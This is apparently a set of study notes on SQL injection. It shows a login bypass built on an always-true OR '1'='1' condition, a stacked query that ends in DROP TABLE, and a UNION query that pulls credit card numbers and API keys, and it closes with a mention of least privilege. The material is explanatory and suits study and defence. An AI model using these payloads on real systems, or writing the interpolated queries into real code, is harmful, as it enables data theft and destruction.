// Always True Attack
SELECT id, username, is_admin, email FROM users 
    WHERE username = '${username}' 
    AND password = '${password}'


SELECT id, username, is_admin, email FROM users 
    WHERE username = 'alice' OR '1'='1' 
    AND password = 'ABCVNDDL'

(username = 'alice') OR ('1'='1' AND password = 'ABCVNDDL')

(username = 'alice') OR (TRUE AND FALSE)

(username = 'alice') OR FALSE

(username = 'alice')


<!-- Query Stacking Attack -->

INSERT INTO users (id, username, password, email, is_admin) 
VALUES (456, 'Jay', 'XYZ', 'attacker@blog.com', 0); 
DROP TABLE users; 
--', 0)


<!-- Data Exfilteration Attack -->

SELECT username, email FROM users WHERE username = '${username}'

SELECT username, email FROM users WHERE username = 'admin' 
UNION 
SELECT credit_card, api_key FROM users WHERE '1'='1'

Principle of Least Previlege